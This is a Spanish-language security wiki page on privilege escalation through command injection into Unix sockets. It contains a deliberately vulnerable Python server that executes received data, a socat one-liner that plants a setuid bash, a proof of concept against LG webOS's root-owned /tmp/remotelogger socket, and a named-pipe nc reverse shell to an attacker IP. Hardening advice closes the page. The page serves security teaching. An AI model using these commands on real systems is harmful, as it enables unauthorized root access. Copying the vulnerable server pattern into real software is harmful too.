# <span class="translation-source-anchor" id="socket-command-injection"></span>Inyección de comandos mediante sockets

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="socket-binding-example-with-python"></span>Ejemplo de enlace a un socket con Python

En el siguiente ejemplo se **crea un socket Unix** (`/tmp/socket_test.s`) y todo lo que se **recibe** se **ejecuta** mediante `os.system`.Sé que no vas a encontrar esto en la práctica, pero el objetivo de este ejemplo es ver cómo es el código que usa sockets Unix y cómo gestionar la entrada en el peor de los casos.

```python:s.py
import socket
import os, os.path
import time
from collections import deque

if os.path.exists("/tmp/socket_test.s"):
  os.remove("/tmp/socket_test.s")

server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
server.bind("/tmp/socket_test.s")
os.system("chmod o+w /tmp/socket_test.s")
while True:
  server.listen(1)
  conn, addr = server.accept()
  datagram = conn.recv(1024)
  if datagram:
    print(datagram)
    os.system(datagram)
    conn.close()
```

**Ejecuta** el código con Python: `python s.py` y **comprueba cómo está escuchando el socket**:

```python
netstat -a -p --unix | grep "socket_test"
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
unix  2      [ ACC ]     STREAM     LISTENING     901181   132748/python        /tmp/socket_test.s
```

**Explotación**

```python
echo "cp /bin/bash /tmp/bash; chmod +s /tmp/bash; chmod +x /tmp/bash;" | socat - UNIX-CLIENT:/tmp/socket_test.s
```

## <span class="translation-source-anchor" id="case-study-root-owned-unix-socket-signal-triggered-escalation-lg-webos"></span>Caso práctico: escalada activada por señales a través de un socket UNIX propiedad de root (LG webOS)

Algunos demonios privilegiados exponen un socket UNIX propiedad de root que acepta entradas no confiables y vincula acciones privilegiadas a identificadores de subprocesos y señales. Si el protocolo permite que un cliente sin privilegios influya en el subproceso nativo al que se apunta, es posible que puedas activar una ruta de código privilegiada y escalar privilegios.<sup>[[1]](#references)[[2]](#references)</sup>

El informe principal y la divulgación describen la siguiente secuencia.<sup>[[1]](#references)[[2]](#references)</sup>

Patrón observado:
- Conectarse a un socket propiedad de root (p. ej., /tmp/remotelogger).
- Crear un subproceso y obtener su ID de subproceso nativo (TID).
- Enviar el TID (empaquetado) más relleno como solicitud; recibir una confirmación.
- Enviar una señal específica a ese TID para activar el comportamiento privilegiado.

La PoC resumida que aparece a continuación reproduce esa secuencia.<sup>[[1]](#references)[[2]](#references)</sup>
Esquema mínimo de la PoC:

```python
import socket, struct, os, threading, time
# Spawn a thread so we have a TID we can signal
th = threading.Thread(target=time.sleep, args=(600,)); th.start()
tid = th.native_id  # Python >=3.8
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/tmp/remotelogger")
s.sendall(struct.pack('<L', tid) + b'A'*0x80)
s.recv(4)  # sync
os.kill(tid, 4)  # deliver SIGILL (example from the case)
```

Para convertir esto en una shell de root, se puede usar un patrón sencillo con una tubería con nombre y nc.<sup>[[2]](#references)</sup>

```bash
rm -f /tmp/f; mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc <ATTACKER-IP> 23231 > /tmp/f
```

Notes:
- Esta clase de vulnerabilidades surge de confiar en valores derivados del estado del cliente sin privilegios (TID) y vincularlos a controladores de señales o lógica privilegiados.<sup>[[1]](#references)</sup>
- Refuerza la seguridad aplicando controles de credenciales en el socket, validando los formatos de los mensajes y desacoplando las operaciones privilegiadas de los identificadores de subprocesos proporcionados externamente.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Jailbreak de webOS por diversión (solo por diversión)](https://ut.buglloc.com/2025/01/webos-jailbreak/)
- [2] [Recorrido de rutas, omisión de autenticación y toma de control total de dispositivos en LG WebOS TV (divulgación de SSD)](https://ssd-disclosure.com/lg-webos-tv-path-traversal-authentication-bypass-and-full-device-takeover/)

{{#include ../../banners/hacktricks-training.md}}
